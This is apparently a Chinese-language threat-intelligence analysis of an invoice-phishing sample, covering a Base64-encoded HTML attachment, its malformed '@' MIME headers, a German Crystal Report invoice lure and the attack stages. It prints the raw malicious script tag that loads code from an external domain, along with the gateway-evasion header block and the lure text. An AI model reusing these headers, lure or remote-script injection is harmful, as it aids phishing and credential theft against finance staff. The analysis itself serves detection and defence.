# [sample] WebPhish_MIMEB64_CrystalReportERP_86d9c83d（畸形 MIME 头与 Base64 封装 Crystal Report 德语服务账单嵌入以色列外域脚本）

* **攻击类型**：Web 邮件附件解析绕过与财务账单钓鱼（Malformed MIME Header + Base64 Invoice Phishing）· `@` 畸形 MIME 属性干扰网关解析与外域 `<script>` 加载
* **活跃时间与地区**：2026-07-02 首次捕获 · 面向德语区企业财务人员（冒用德国企业 `BRUNS Pflanzen-Export GmbH & Co. KG`）；原始档案未披露具体感染数量与涉案金额
* **涉事软件与样本**：
  * **附件名与 MIME 畸形头**：`4-2252493_Servicerechnung.html`（原档案标题亦记为 `404-2252493_Servicerechnung.html`；MIME 头使用 `name@4-2252493_Servicerechnung.html` 与 `filename@4-2252493_Servicerechnung.html`；总体积 `5,155` 字节）
  * **伪装模板与冒用实体**：`Crystal Report Viewer`、冒用 `BRUNS Pflanzen-Export GmbH & Co. KG`
  * **恶意家族**：`MIME-Base64-InvoicePhish`
  * **解码后外部脚本 URL**：`hxxps://shimritelisha[.]co[.]il/?u=wj25zpzdu7azpkiplswil5y`（嵌入 Base64 解码后的 `#DetailSection1` 区域）
  * **SHA-256**：`86d9c83dc03e55d1c15f2d393bf6d4e55b47ad018a2c45202721a86a472ee978`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/MIME-Base64-InvoicePhish_86d9c83dc03e_86d9c83dc03e55d1c15f2d393bf6d4e55b47ad018a2c45202721a86a472ee978.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/MIME-Base64-InvoicePhish_86d9c83dc03e55d1.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：畸形 MIME 参数与 Base64 封装邮件投递

* **行为序列与强迫交互**：
  1. 攻击者构造纯文本 MIME 封装的附件载荷投递至目标邮箱：其 `Content-Type` 与 `Content-Disposition` 头部刻意用 `@` 符号替代标准键值分隔符 `=`，写成 `name@4-2252493_Servicerechnung.html` 和 `filename@4-2252493_Servicerechnung.html`，以干扰部分静态安全网关与 MIME 解析器的边界识别。
  2. 正文紧接 `Content-Transfer-Encoding: base64`，将完整 XHTML 账单页面编码为 Base64 文本块，防止明文关键字直接暴露在传输层邮件内容中。
* **真实诱骗原话 / 界面文案**：

> **【附件命名与服务账单诱饵标签】**
> * `"4-2252493_Servicerechnung.html"`（德语：`Servicerechnung` 意为“服务账单/发票”，配合单号前缀模拟财务对账单附件）

#### 阶段 2：客户端解码呈现 Crystal Report 德语服务账单

* **行为序列与强迫交互**：
  1. 邮件客户端或受害者解码展开附件并打开后，Base64 主体还原为标准的 `Crystal Report Viewer` XHTML 1.0 Transitional 文档。
  2. 页面展示与同类家族样本一致的德语订单发票确认文本，落款为 `BRUNS Pflanzen-Export GmbH & Co. KG`，提示收件人核对附件发票并说明邮件为自动生成。
* **真实诱骗原话 / 界面文案**：

> **【Base64 解码后的德语账单页面正文与标题】**
> * `"Crystal Report Viewer"`（网页标题）
> * `"Sehr geehrte Damen und Herren,"`（德语：“尊敬的女士们、先生们，”）
> * `"herzlichen Dank für Ihren Auftrag. Im Anhang finden Sie die entsprechende Rechnung."`（德语：“衷心感谢您的订单。您在附件中可找到相应的发票。”）
> * `"Bitte beachten Sie, dass diese E-Mail automatisch generiert wurde."`（德语：“请注意，此电子邮件为自动生成。”）
> * `"Bei Rückfragen stehen wir Ihnen jederzeit zur Verfügung!"`（德语：“如有任何疑问，我们随时为您服务！”）
> * `"Mit freundlichen Grüßen, BRUNS Pflanzen-Export GmbH & Co. KG"`（德语：“致以诚挚问候，BRUNS Pflanzen-Export GmbH & Co. KG”）

#### 阶段 3：触发 `#DetailSection1` 内嵌以色列外域追踪脚本

* **行为序列与强迫交互**：
  1. 浏览器渲染解码后的 XHTML 页面时，执行 `<div id="DetailSection1">` 中内嵌的 `<script src="https://shimritelisha.co.il/?u=wj25zpzdu7azpkiplswil5y"></script>`。
  2. 23 位追踪参数 `u=wj25zpzdu7azpkiplswil5y` 将受害者回连至以色列域名 `shimritelisha[.]co[.]il`（疑似被入侵站点或攻击者控制节点），实现打开追踪与后续动态脚本加载。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（恶意脚本随报表区域静默触发）。

#### 阶段 4：远端动态响应与后续钓鱼边界

* **行为序列与强迫交互**：
  1. 远端 `shimritelisha[.]co[.]il` 返回脚本后，可在渲染态重定向或注入下一阶段交互页面。
  2. 静态实测边界说明：对落盘样本的完整 Base64 解码核验确认，解码后的 XHTML 主体中不存在 `<form>` 或 `<input type="password">` 表单控件；真实凭证收集或恶意载荷投递发生于 `shimritelisha[.]co[.]il` 下发的动态阶段，本地静态样本仅覆盖投递与外域脚本触发环节。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远端脚本响应内容未包含在本地单包实样内）。

---

### 真实样本静态逆向与代码对抗特征

* **畸形 MIME 头部构造（`@` 替代 `=`）**：
  * 样本首部并非 `<html` 或 `<!DOCTYPE`，而是以 `Content-Type` 起始并破坏标准 MIME 参数赋值语法，测试不同解析器在容错解码与静态过滤之间的差异：
```text
Content-Type: application/octet-stream; name@4-2252493_Servicerechnung.html
Content-Transfer-Encoding: base64
Content-Disposition: attachment; filename@4-2252493_Servicerechnung.html
```
* **Base64 解码后的 `Crystal Report Viewer` 视图与外域脚本注入**：
  * 解码主体与样本 `57ada9fe` 共享同一套 `Crystal Report Viewer` 模板（`div.crystalstyle`、`js/dhtmllib/images/transp.gif`、德语 `BRUNS Pflanzen-Export GmbH & Co. KG` 文案），仅更换了 CSS GUID 类名并将外链脚本置于 `#DetailSection1` 内：
```html
<div id="DetailSection1" style="z-index:3;top:0px;left:0px;width:680px;height:155px;">
  <script src="https://shimritelisha.co.il/?u=wj25zpzdu7azpkiplswil5y"></script>
</div>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 MIME/HTML 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`MalwareBazaar_Live`（家族分类：`MIME-Base64-InvoicePhish`）
  * **SHA-256**：`86d9c83dc03e55d1c15f2d393bf6d4e55b47ad018a2c45202721a86a472ee978`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/MIME-Base64-InvoicePhish_86d9c83dc03e_86d9c83dc03e55d1c15f2d393bf6d4e55b47ad018a2c45202721a86a472ee978.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/MIME-Base64-InvoicePhish_86d9c83dc03e55d1.html`
  * **本地历史归档样本路径**：[86d9c83dc03e55d1c15f2d393bf6d4e55b47ad018a2c45202721a86a472ee978.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/86d9c83dc03e55d1/86d9c83dc03e55d1c15f2d393bf6d4e55b47ad018a2c45202721a86a472ee978.html)
